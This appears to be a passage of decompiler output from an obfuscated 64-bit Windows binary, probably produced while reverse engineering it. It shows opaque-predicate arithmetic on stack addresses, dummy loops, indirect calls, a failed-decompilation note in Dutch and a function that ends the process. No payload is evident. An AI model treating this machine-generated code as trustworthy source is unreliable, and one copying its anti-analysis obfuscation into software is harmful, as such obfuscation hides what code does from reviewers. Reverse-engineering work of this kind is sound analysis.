    uVar33 = local_4c + 0x80216e32 ^ 0xfc4e1df7;
    puVar32 = puVar31;
    DAT_1400c3820 = uVar23;
    if (!(bool)((bVar45 | (uVar14 * -0x589e5800 | uVar14 * -0x57eb13cb >> 0x15) ==
                          (uVar43 * -0x589e5800 | uVar43 * -0x57eb13cb >> 0x15) + 1) &
               (bVar45 | (uVar38 * 0x7b9e2800 | uVar38 * 0x7c6f73c5 >> 0x15) ==
                         (uVar33 * 0x7b9e2800 | uVar33 * 0x7c6f73c5 >> 0x15)))) {
      *(undefined8 *)(puVar31 + -8) = 0x140047426;
      lVar16 = FUN_1400a69b0();
      lVar16 = -lVar16;
      puVar24 = (uint *)(puVar31 + lVar16);
      *(undefined8 *)(puVar31 + lVar16 + -8) = 0x140047436;
      lVar17 = FUN_1400a69b0();
      lVar17 = -lVar17;
      pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
      *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x140047446;
      lVar18 = FUN_1400a69b0();
      lVar18 = -lVar18;
      *puVar24 = 0x1bf33110;
      uVar14 = (*puVar24 ^ 0xcb7b0e0c) * -0x61c8864f;
      uVar14 = uVar14 ^ uVar14 >> 7;
      *pdVar29 = (double)(int)uVar14;
      *puVar24 = (uint)(longlong)*pdVar29;
      puVar31[lVar18 + lVar17 + lVar16] = 0x3e;
      puVar31[lVar18 + lVar17 + lVar16 + 1] = 0x60;
      puVar31[lVar18 + lVar17 + lVar16 + 2] = 0x79;
      puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x69;
      uVar35 = CONCAT44(uVar14,uVar14);
      *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x1400474a0;
      lVar19 = FUN_1400a69b0();
      puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
      *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
    }
    plVar40 = local_1d8;
    local_5c = (int)&local_5c + 0x4b7fabcb;
    uStack_19c = (((local_44 ^ (uint)&local_45) + 0xf39766e8 ^ 0xff3b0ed5) * 0x6341e800 >> 0xf & 1)
                 == 0;
    if (!(bool)uStack_19c) {
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
      puStack_238 = &LAB_1400475d0;
      uStack_1a0 = 0;
    }
    local_64 = (int)&local_64 + 0x9e376949;
    *(undefined8 *)(puVar32 + -0x28) = 0x1400475e9;
    (*pcVar41)(plVar40);
    puStack_2f0 = &LAB_1400475fe;
  }
  uStack_1a4 = (((local_44 ^ (uint)&local_45) + 0x93178fc3 ^ 0xc055ea91) * 0x132a9800 >> 0xc & 1) ==
               0;
  puVar31 = puVar32;
  if (!(bool)uStack_1a4) {
    uVar38 = (uint)&local_45;
    uVar14 = local_4c ^ uVar38 ^ 0xeb88c022;
    uVar23 = DAT_1400c3820 + (uVar14 * 0x3b24bb80 ^ uVar14 * -0x1989b689 >> 0xd);
    uVar36 = ((ulonglong)&local_45 & 0xffffffff) * 0x3e;
    uVar27 = (ulonglong)local_4c * 0x3e;
    uVar26 = (ulonglong)DAT_1400c3820 * 6;
    uVar37 = uVar36 + uVar27 + uVar26;
    auVar7._8_8_ = 0;
    auVar7._0_8_ = uVar37;
    uVar25 = uVar36 % 0x1fd + uVar27 % 0x1fd + uVar26 % 0x1fd;
    auVar8._8_8_ = 0;
    auVar8._0_8_ = uVar25;
    bVar45 = uVar37 % 0xfb == (uVar36 % 0xfb + uVar27 % 0xfb + uVar26 % 0xfb) % 0xfb &&
             (((int)uVar37 + SUB164(auVar7 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd ^
              (int)uVar25 + SUB164(auVar8 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) & 0xffffU) == 0;
    uVar14 = local_4c ^ 0x6343760f;
    uVar43 = local_4c ^ 0x6343760f;
    uVar38 = local_4c ^ uVar38 ^ 0xc8e40b68;
    if ((uVar38 + 0xdf449195 + (uVar38 ^ uVar38 + 0xdf449195) * -0x20bb6e6b >> 0xe & 1) == 0) {
      bVar45 = bVar45 && uVar14 + 0x436083de + (uVar14 ^ uVar14 + 0x436083de) * 0x436083df ==
                         uVar43 + 0x436083de + (uVar43 ^ uVar43 + 0x436083de) * 0x436083df;
    }
    uVar14 = local_4c + 0xb35525f7 ^ 0xf090597e;
    uVar43 = local_4c + 0xb35525f7 ^ 0xf090597e;
    DAT_1400c3820 = uVar23;
    if (!(bool)((bVar45 | ((local_4c ^ 0x7aaf9003) * 0x5b111080 ^
                          (local_4c ^ 0x7aaf9003) * -0x3349dddf >> 0xd) ==
                          ((local_4c ^ 0x7aaf9003) * 0x5b111080 ^
                          (local_4c ^ 0x7aaf9003) * -0x3349dddf >> 0xd) + 1) &
               (bVar45 | (uVar14 * 0x2be44800 | uVar14 * 0x43c57c89 >> 0x15) ==
                         (uVar43 * 0x2be44800 | uVar43 * 0x43c57c89 >> 0x15)))) {
      *(undefined8 *)(puVar32 + -8) = 0x1400478d6;
      lVar16 = FUN_1400a69b0();
      lVar16 = -lVar16;
      puVar24 = (uint *)(puVar32 + lVar16);
      *(undefined8 *)(puVar32 + lVar16 + -8) = 0x1400478e6;
      lVar17 = FUN_1400a69b0();
      lVar17 = -lVar17;
      pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
      *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x1400478f6;
      lVar18 = FUN_1400a69b0();
      lVar18 = -lVar18;
      *puVar24 = 0x42afcab4;
      uVar14 = (*puVar24 ^ 0xb8ff4f8e) * -0x61c8864f;
      uVar14 = uVar14 ^ uVar14 >> 7;
      *pdVar29 = (double)(int)uVar14;
      *puVar24 = (uint)(longlong)*pdVar29;
      puVar32[lVar18 + lVar17 + lVar16] = 0;
      puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x2b;
      puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x42;
      puVar32[lVar18 + lVar17 + lVar16 + 3] = 0x49;
      uVar35 = CONCAT44(uVar14,uVar14);
      *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x140047950;
      lVar19 = FUN_1400a69b0();
      puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
      *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
    }
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
    } while (uVar14 < ((uint)&local_45 & 3) + 1);
  }
  local_58 = (int)&local_58 + 0x3a044bf3;
  puVar32 = puVar31;
  if (local_1ec == 0) {
    uStack_1ac = (((local_44 ^ (uint)&local_45) + 0x11c3447d ^ 0xdc59d398) * -0x3265681b >> 0x1d & 1
                 ) == 0;
    if (!(bool)uStack_1ac) {
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
    }
    uStack_1b4 = ((local_44 ^ (uint)&local_45 ^ 0x535ea4f3) * 0x37aed80 >> 0x15 & 1) == 0;
    if (!(bool)uStack_1b4) {
      uVar43 = (uint)&local_45;
      uVar14 = local_4c ^ uVar43 ^ 0x5be71093;
      uVar14 = (uVar14 * 0x54eeac80 ^ uVar14 * -0x15622a7 >> 0xd) & 0x3ff;
      uVar23 = local_4c ^ uVar43 ^ 0x4a9377af;
      uVar23 = (uVar23 * -0x2eda3680 ^ uVar23 * 0x29a24b93 >> 0xd) & 0x3ff;
      uVar26 = ((ulonglong)local_4c + ((ulonglong)(uVar14 << 0xd) - (ulonglong)uVar14)) * 0x14;
      uVar36 = (((ulonglong)&local_45 & 0xffffffff) +
               ((ulonglong)(uVar23 << 0xd) - (ulonglong)uVar23)) * 9;
      auVar9._8_8_ = 0;
      auVar9._0_8_ = uVar26 + uVar36;
      auVar10._8_8_ = 0;
      auVar10._0_8_ = uVar36;
      auVar11._8_8_ = 0;
      auVar11._0_8_ = uVar26;
      uVar27 = uVar26 + SUB168(auVar11 * ZEXT816(0x8004002001001),8) * -0x1fff +
               uVar36 + SUB168(auVar10 * ZEXT816(0x8004002001001),8) * -0x1fff;
      auVar12._8_8_ = 0;
      auVar12._0_8_ = uVar27;
      bVar45 = uVar26 + uVar36 + SUB168(auVar9 * ZEXT816(0x8004002001001),8) * -0x1fff ==
               uVar27 + SUB168(auVar12 * ZEXT816(0x8004002001001),8) * -0x1fff;
      uVar14 = local_4c ^ 0x22843f89;
      uVar23 = local_4c ^ 0x22843f89;
      if ((((local_4c ^ uVar43) + 0x3a113e7 ^ 0x19589) * 0x4337800 >> 0x10 & 1) == 0) {
        bVar45 = bVar45 && uVar14 + 0xd8189754 + (uVar14 ^ uVar14 + 0xd8189754) * -0x27e768ab ==
                           uVar23 + 0xd8189754 + (uVar23 ^ uVar23 + 0xd8189754) * -0x27e768ab;
      }
      uVar14 = local_4c + 0x213dba4b ^ 0xa27d2dec;
      uVar23 = local_4c + 0x213dba4b ^ 0xa27d2dec;
      if (!(bool)((bVar45 | (uVar14 * 0x4bd3800 | uVar14 * -0x7cbf6859 >> 0x15) ==
                            (uVar23 * 0x4bd3800 | uVar23 * -0x7cbf6859 >> 0x15) + 1) &
                 (bVar45 | ((local_4c ^ 0x625b2f00) * -0x12661180 ^
                           (local_4c ^ 0x625b2f00) * 0x7db33dd >> 0xd) ==
                           ((local_4c ^ 0x625b2f00) * -0x12661180 ^
                           (local_4c ^ 0x625b2f00) * 0x7db33dd >> 0xd)))) {
        *(undefined8 *)(puVar31 + -8) = 0x140047d56;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar31 + lVar16);
        *(undefined8 *)(puVar31 + lVar16 + -8) = 0x140047d66;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
        *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x140047d76;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0xccc73167;
        uVar14 = (*puVar24 ^ 0xfc1983ce) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar31[lVar18 + lVar17 + lVar16] = 0x54;
        puVar31[lVar18 + lVar17 + lVar16 + 1] = 0x1f;
        puVar31[lVar18 + lVar17 + lVar16 + 2] = 0xe;
        puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x27;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x140047dd0;
        lVar19 = FUN_1400a69b0();
        puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
      uStack_1b8 = 0;
    }
    local_5c = (int)&local_5c + 0x1e97ffa9;
    *(undefined8 *)(puVar32 + -0x28) = 0x140047e5f;
    (*DAT_1400c3840)();
    puStack_268 = &LAB_140047e74;
  }
  uVar14 = local_44 ^ (uint)&local_45 ^ 0x8463aa70;
  uVar23 = uVar14 + 0xc4fe9203;
  uStack_1bc = (uVar23 + (uVar14 ^ uVar23) * -0x3b016dfd >> 7 & 1) == 0;
  if (!(bool)uStack_1bc) {
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
    } while (uVar14 < ((uint)&local_45 & 3) + 1);
    uStack_1c0 = 0;
  }
  if (((local_44 ^ (uint)&local_45 ^ 0x9919be05) * 0x290e67fb >> 0x10 & 1) != 0) {
    uVar14 = (uint)&local_45;
    bVar45 = uVar14 * uVar14 * 4 == uVar14 * 2 * uVar14 * 2;
    uVar23 = local_4c + 0x863b42fe ^ 0x5beac225;
    uVar43 = local_4c + 0x863b42fe ^ 0x5beac225;
    if ((((local_4c ^ uVar14) + 0xaf4cf975 ^ 0x324630) * 0x1c7ebf45 >> 0x17 & 1) == 0) {
      bVar45 = bVar45 && (uVar23 * -0x73f92800 | uVar23 * -0x222e7f25 >> 0x15) ==
                         (uVar43 * -0x73f92800 | uVar43 * -0x222e7f25 >> 0x15);
    }
    if (!(bool)((bVar45 | ((local_4c ^ 0xfccdc81c) * -0x44f3c880 ^
                          (local_4c ^ 0xfccdc81c) * 0x2176186f >> 0xd) ==
                          ((local_4c ^ 0xfccdc81c) * -0x44f3c880 ^
                          (local_4c ^ 0xfccdc81c) * 0x2176186f >> 0xd) + 1) &
               (bVar45 | ((local_4c ^ 0x18ea39f8) * 0xd535380 ^
                         (local_4c ^ 0x18ea39f8) * -0x7fe55959 >> 0xd) ==
                         ((local_4c ^ 0x18ea39f8) * 0xd535380 ^
                         (local_4c ^ 0x18ea39f8) * -0x7fe55959 >> 0xd)))) {
      *(undefined8 *)(puVar32 + -8) = 0x140048106;
      lVar16 = FUN_1400a69b0();
      lVar16 = -lVar16;
      puVar24 = (uint *)(puVar32 + lVar16);
      *(undefined8 *)(puVar32 + lVar16 + -8) = 0x140048116;
      lVar17 = FUN_1400a69b0();
      lVar17 = -lVar17;
      pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
      *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x140048126;
      lVar18 = FUN_1400a69b0();
      lVar18 = -lVar18;
      *puVar24 = 0xf7fbd76d;
      uVar14 = (*puVar24 ^ 0x95a9083a) * -0x61c8864f;
      uVar14 = uVar14 ^ uVar14 >> 7;
      *pdVar29 = (double)(int)uVar14;
      *puVar24 = (uint)(longlong)*pdVar29;
      puVar32[lVar18 + lVar17 + lVar16] = 0x3b;
      puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x24;
      puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x60;
      puVar32[lVar18 + lVar17 + lVar16 + 3] = 0x49;
      uVar35 = CONCAT44(uVar14,uVar14);
      *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x140048180;
      lVar19 = FUN_1400a69b0();
      *(undefined8 *)(puVar32 + ((lVar18 + lVar17 + lVar16) - lVar19)) = uVar35;
    }
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
    } while (uVar14 < ((uint)&local_45 & 3) + 1);
  }
  return local_1dc;
}

/* ---- FUN_140048260 @ 0x140048260 ---- */
/* decompile mislukt: Exception while decompiling 140048260: process: timeout
 */

/* ---- str_140056f60 @ 0x140056f60 ---- */
longlong str_140056f60(void)

{
  FUN_1400a5bc0(0x1400a7a9e,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xbc0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xbc0;
}

/* ---- FUN_140056fb0 @ 0x140056fb0 ---- */
void FUN_140056fb0(longlong param_1)

{
  uint local_24c;
  undefined1 local_248;
  undefined1 local_244;
  uint local_240;
  uint local_23c;
  uint local_238;
  uint local_234;
  uint local_230;
  uint local_22c;
  longlong local_228;
  undefined4 local_21c;
  undefined1 local_218 [536];
  
  local_24c = (uint)&local_24c ^ 0xa9634cc8;
  local_22c = (uint)&local_22c ^ 0x3ef49bc2;
  local_230 = (uint)&local_230 ^ 0x261321be;
  local_234 = (uint)&local_234 ^ 0x68e26768;
  local_238 = (uint)&local_238 ^ 0xe20dfe2b;
  local_23c = (uint)&local_23c ^ 0xbbc72004;
  local_240 = (uint)&local_240 ^ 0x7869da68;
  local_21c = 0x58c98595;
  local_248 = 1;
  local_228 = param_1;
  (*(code *)PTR_FUN_1400a83c8)();
  local_244 = 1;
  (*(code *)PTR_FUN_1400a8360)(local_218,0x104,local_228,0xffffffffffffffff);
  FUN_140040700(local_218);
                    /* WARNING: Subroutine does not return */
  ExitProcess(0);
}

